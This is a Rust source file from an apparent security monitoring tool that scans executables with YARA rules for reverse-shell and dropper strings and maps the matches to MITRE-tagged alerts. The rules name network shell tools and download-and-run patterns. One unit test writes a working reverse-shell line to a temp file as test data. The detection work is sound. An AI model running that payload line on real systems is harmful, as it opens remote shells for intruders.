//! YARA content scanning (the `yara` feature) — T1027 / malicious-content detection.
//!
//! Uses `yara-x` (a pure-Rust YARA engine — no C dependency, no entitlement) to scan an
//! executable's bytes against a built-in ruleset for the string fingerprints of droppers and
//! reverse shells. It is **off by default**: YARA pulls in a large dependency tree and scanning
//! every binary is costly, so the engine only invokes it for genuinely suspect executables
//! (unsigned/invalid signature, or run from a staging directory) and behind `--features yara`.
//!
//! Rule → (technique, severity, title) is mapped in Rust rather than parsed from YARA metadata, so
//! the mapping is type-checked and the rule text stays portable.

use redoubt_core::{Alert, Event, Severity};
use yara_x::Rules;

/// Largest file we will read into memory to scan — a guard against a huge binary stalling the loop.
const MAX_SCAN_BYTES: u64 = 32 * 1024 * 1024;

/// The built-in ruleset. Deliberately small and string-based; a real deployment would load a
/// curated set. Identifiers here must match [`classify`].
const BUILTIN_RULES: &str = r#"
rule Redoubt_Reverse_Shell {
    strings:
        $tcp = "/dev/tcp/"
        $bash_i = "bash -i"
        $sh_i = "sh -i"
        $py = "pty.spawn"
    condition:
        any of them
}

rule Redoubt_Dropper_Markers {
    strings:
        $curl = "curl -s"
        $wget = "wget -q"
        $chmod = "chmod +x"
        $pipe_sh = "| sh"
        $pipe_bash = "| bash"
    condition:
        2 of them
}
"#;

/// Map a matching rule identifier to its (rule_id, technique, severity, title).
fn classify(identifier: &str) -> (&'static str, &'static str, Severity, &'static str) {
    match identifier {
        "Redoubt_Reverse_Shell" => (
            "yara_reverse_shell",
            "T1059",
            Severity::High,
            "Reverse-shell content detected",
        ),
        "Redoubt_Dropper_Markers" => (
            "yara_dropper_markers",
            "T1027",
            Severity::Medium,
            "Dropper/download-and-run content detected",
        ),
        _ => ("yara_match", "T1027", Severity::Medium, "YARA rule matched"),
    }
}

/// A compiled YARA ruleset. `Rules` is `Send + Sync`, so one scanner is shared across the loop; a
/// lightweight `yara_x::Scanner` is created per scan.
pub struct YaraScanner {
    rules: Rules,
}

impl YaraScanner {
    /// Compile the built-in ruleset. Returns the compile error as a string on failure.
    pub fn with_builtin_rules() -> Result<Self, String> {
        let mut compiler = yara_x::Compiler::new();
        compiler
            .add_source(BUILTIN_RULES)
            .map_err(|e| format!("YARA compile error: {e}"))?;
        Ok(YaraScanner { rules: compiler.build() })
    }

    /// Scan the file at `path`, returning an [`Alert`] per matching rule. Errors (unreadable /
    /// oversize file) yield no alerts rather than failing the event.
    pub fn scan_path(&self, path: &str, event: &Event, pid: Option<i32>) -> Vec<Alert> {
        if std::fs::metadata(path).map(|m| m.len()).unwrap_or(u64::MAX) > MAX_SCAN_BYTES {
            return Vec::new();
        }
        let bytes = match std::fs::read(path) {
            Ok(b) => b,
            Err(_) => return Vec::new(),
        };
        let mut scanner = yara_x::Scanner::new(&self.rules);
        let results = match scanner.scan(&bytes) {
            Ok(r) => r,
            Err(_) => return Vec::new(),
        };

        results
            .matching_rules()
            .map(|m| {
                let (rule_id, mitre, severity, title) = classify(m.identifier());
                Alert {
                    ts_ms: event.ts_ms,
                    rule_id: rule_id.to_string(),
                    title: title.to_string(),
                    severity,
                    mitre: Some(mitre.to_string()),
                    detail: format!("YARA rule {} matched {path}", m.identifier()),
                    pid,
                }
            })
            .collect()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use redoubt_core::EventKind;

    #[test]
    fn builtin_rules_compile() {
        assert!(YaraScanner::with_builtin_rules().is_ok());
    }

    #[test]
    fn detects_reverse_shell_content() {
        let scanner = YaraScanner::with_builtin_rules().unwrap();
        let f = std::env::temp_dir().join("redoubt-yara-test-payload");
        std::fs::write(&f, b"harmless preamble ... bash -i >& /dev/tcp/10.0.0.1/4444 ...").unwrap();
        let event = Event::new(EventKind::FileCreated { path: f.display().to_string() });
        let alerts = scanner.scan_path(&f.display().to_string(), &event, Some(1));
        std::fs::remove_file(&f).ok();
        assert!(alerts.iter().any(|a| a.rule_id == "yara_reverse_shell"));
    }

    #[test]
    fn clean_file_yields_no_alerts() {
        let scanner = YaraScanner::with_builtin_rules().unwrap();
        let f = std::env::temp_dir().join("redoubt-yara-clean");
        std::fs::write(&f, b"just some ordinary bytes with nothing suspicious").unwrap();
        let event = Event::new(EventKind::FileCreated { path: f.display().to_string() });
        let alerts = scanner.scan_path(&f.display().to_string(), &event, None);
        std::fs::remove_file(&f).ok();
        assert!(alerts.is_empty());
    }
}
